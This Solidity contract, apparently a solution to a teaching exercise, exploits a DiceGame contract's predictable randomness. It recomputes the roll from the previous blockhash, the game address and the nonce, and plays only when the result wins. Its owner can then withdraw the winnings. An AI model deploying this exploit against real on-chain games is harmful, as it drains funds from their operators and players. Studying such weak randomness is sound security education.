// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;

import "./DiceGame.sol";

contract RiggedRoll {
    DiceGame public diceGame;
    address public owner;

    constructor(address payable diceGameAddress) {
        diceGame = DiceGame(diceGameAddress);
        owner = msg.sender;
    }

    receive() external payable {}

    function riggedRoll() external {
        require(address(this).balance >= 0.002 ether, "Not enough ETH");

        // Reproduce DiceGame randomness EXACTLY
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(
            abi.encodePacked(
                prevHash,
                address(diceGame),
                diceGame.nonce()
            )
        );

        uint256 roll = uint256(hash) % 16;

        if (roll < 6) {
            diceGame.rollTheDice{ value: 0.002 ether }();
        } else {
            revert("Not a winning roll");
        }
    }

    function withdraw(address _to, uint256 _amount) external {
        require(msg.sender == owner, "Only owner");
        (bool sent, ) = _to.call{ value: _amount }("");
        require(sent, "Withdraw failed");
    }
}
